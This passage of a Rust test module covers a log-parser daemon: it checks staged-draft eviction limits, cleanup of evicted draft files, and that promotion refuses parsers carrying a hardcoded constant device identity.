        assert!(st.staged_drafts.keys().any(|k| k.tenant_id == "quiet"));
        // Replacing a draft is not growth.
        assert!(add(&mut st, "third", 6, 60).is_empty());
        assert_eq!(st.staged_evicted, 4);
    }

    /// Many tenants with one draft each used to pass the total limits: the new tenant was picked
    /// as the largest, had nothing else to give, and the loop ended.
    #[test]
    fn f264_many_tenants_with_one_draft_each_stay_within_the_total_limits() {
        let run = |limits: StagedDraftLimits, bytes: fn(i64) -> usize, reverse: bool| {
            let mut st = ForgeDaemonState::default();
            for i in 1..=50i64 {
                let name = format!("t{:04}", if reverse { 1_000 - i } else { i });
                let (k, d) = staged(&name, i, bytes(i));
                st.insert_staged_draft(k.clone(), d, limits);
                assert!(st.staged_drafts.contains_key(&k), "the new draft stays");
                let total: usize = st.staged_drafts.values().map(|d| d.parser_yaml.len()).sum();
                assert!(st.staged_drafts.len() <= limits.total_drafts, "{}", st.staged_drafts.len());
                assert!(total <= limits.total_bytes, "{total}");
            }
            st
        };
        let limits = StagedDraftLimits { tenant_drafts: 3, tenant_bytes: 1_000, total_drafts: 4, total_bytes: 1_000 };
        for reverse in [false, true] {
            // Equal sizes: the four newest stay.
            let st = run(limits, |_| 10, reverse);
            let mut kept: Vec<i64> = st.staged_drafts.values().map(|d| d.staged_at_ms).collect();
            kept.sort_unstable();
            assert_eq!(kept, [47, 48, 49, 50]);
            // Each new tenant is larger than all before it.
            run(StagedDraftLimits { total_drafts: 100, ..limits }, |i| 10 * i as usize, reverse);
        }

        // Over the count, the tenant with the most drafts gives one, not the one with most bytes.
        let limits = StagedDraftLimits { tenant_drafts: 10, tenant_bytes: 1_000, total_drafts: 5, total_bytes: 10_000 };
        let mut st = ForgeDaemonState::default();
        for (t, n, bytes) in [("big", 1, 900), ("many", 2, 10), ("many", 3, 10), ("many", 4, 10), ("many", 5, 10)] {
            let (k, d) = staged(t, n, bytes);
            assert!(st.insert_staged_draft(k, d, limits).is_empty());
        }
        let (k, d) = staged("new", 6, 10);
        let dropped = st.insert_staged_draft(k, d, limits);
        assert_eq!(dropped.iter().map(|d| (d.tenant_id.as_str(), d.staged_at_ms)).collect::<Vec<_>>(), [("many", 2)]);
    }

    #[test]
    fn f264_drift_and_promotion_maps_are_bounded() {
        let mut st = ForgeDaemonState::default();
        for rev in 0..50 {
            st.record_staged_drift("t", "p".to_string(), rev);
        }
        assert_eq!(st.staged_drift_keys.len(), 1);
        for i in 0..(MAX_DAEMON_TRACKED_ENTRIES as i64 + 50) {
            st.record_staged_drift("t", format!("p{i}"), 1);
            st.record_promoted("t", &format!("p{i}"), i);
        }
        assert!(st.staged_drift_keys.len() <= MAX_DAEMON_TRACKED_ENTRIES);
        assert_eq!(st.last_promoted_at_ms.len(), MAX_DAEMON_TRACKED_ENTRIES);
        assert!(!st.last_promoted_at_ms.contains_key(&("t".to_string(), "p0".to_string())));
    }

    #[test]
    fn f264_dropped_drafts_lose_their_files_and_are_reported() {
        let dir = tempfile::tempdir().unwrap();
        let path = persist_staged_draft_atomic(dir.path(), "t", "old", "name: old").unwrap();
        let kept = persist_staged_draft_atomic(dir.path(), "t", "new", "name: new").unwrap();
        let (_, mut d) = staged("t", 1, 1);
        d.staged_path = Some(path.display().to_string());
        let mut report = ForgeDaemonCycleReport::default();
        drop_evicted_drafts(Some(dir.path()), "t", &[d], &mut report);
        assert!(!path.exists() && kept.exists());
        assert_eq!(report.errors.len(), 1);
        let tenant_dir = kept.parent().unwrap().parent().unwrap();
        assert_eq!(oldest_staged_dirs(tenant_dir, 1).len(), 0);
        persist_staged_draft_atomic(dir.path(), "t", "newer", "name: newer").unwrap();
        assert_eq!(oldest_staged_dirs(tenant_dir, 1).len(), 1);
    }

    /// f113: every way to activate a parser refuses a hidden constant identity, except loading a
    /// revision an older release already accepted (an upgrade must not stop its events).
    #[tokio::test]
    async fn f113_constant_identity_is_refused_on_every_new_promotion() {
        use ocsf_forge::ir::{FieldBinding, TransformOp};

        let samples: Vec<String> = (0..12)
            .map(|i| format!(
                r#"{{"timestamp":"2026-12-01T01:00:{i:02}Z","src_ip":"10.1.1.{i}","dst_ip":"10.1.2.{i}","action":"allow","msg":"m{i}"}}"#
            ))
            .collect();
        let bridge = ForgeAutoSynthesizer::offline();
        let artifact = bridge
            .forge_only(&samples, Some("f113_feed"))
            .await
            .expect("offline forge");
        assert!(artifact.verification.passed);

        let poisoned = |transform: TransformOp| {
            let mut a = artifact.clone();
            a.ir.router.branches[0].bindings.push(FieldBinding {
                target_path: "device.hostname".to_string(),
                transform,
                omit_if_empty: true,
            });
            a.parser_vrl = compile_ir_to_vrl_with_contract(&a.ir, OcsfContract::global()).unwrap();
            a.parser_yaml = ocsf_forge::vrl_compiler::render_parser_yaml(&a.ir, &a.parser_vrl).unwrap();
            a
        };
        let direct = TransformOp::Constant { value: serde_json::json!("dc01") };
        let hidden = TransformOp::Lowercase { input: Box::new(direct.clone()) };
        let promote = |yaml: &str, stored: bool| {
            bridge
                .promote_parser_yaml_with_replace_mode(
                    &ParserRegistry::new(), yaml, Some("t"), None, &[], Some("f113_feed"),
                    &samples, None, None, false, false, stored,
                )
                .unwrap()
        };
        assert!(promote(&artifact.parser_yaml, false).promoted, "the unmodified parser is fine");
        for (op, stored_ok) in [(direct, false), (hidden, true)] {
            let bad = poisoned(op);
            let res = promote(&bad.parser_yaml, false);
            assert!(!res.promoted);
            assert!(res.diagnostics.iter().any(|d| d.code == "IR_CONSTANT_IDENTITY"), "{:?}", res.diagnostics);
            assert_eq!(promote(&bad.parser_yaml, true).promoted, stored_ok);

            let res = bridge
                .promote_verified_artifact(&ParserRegistry::new(), bad, "t", "fp", &samples, None)
                .unwrap();
            assert!(!res.promoted, "the LLM and daemon path");
            assert!(res.diagnostics.iter().any(|d| d.code == "IR_CONSTANT_IDENTITY"));
        }
    }
}
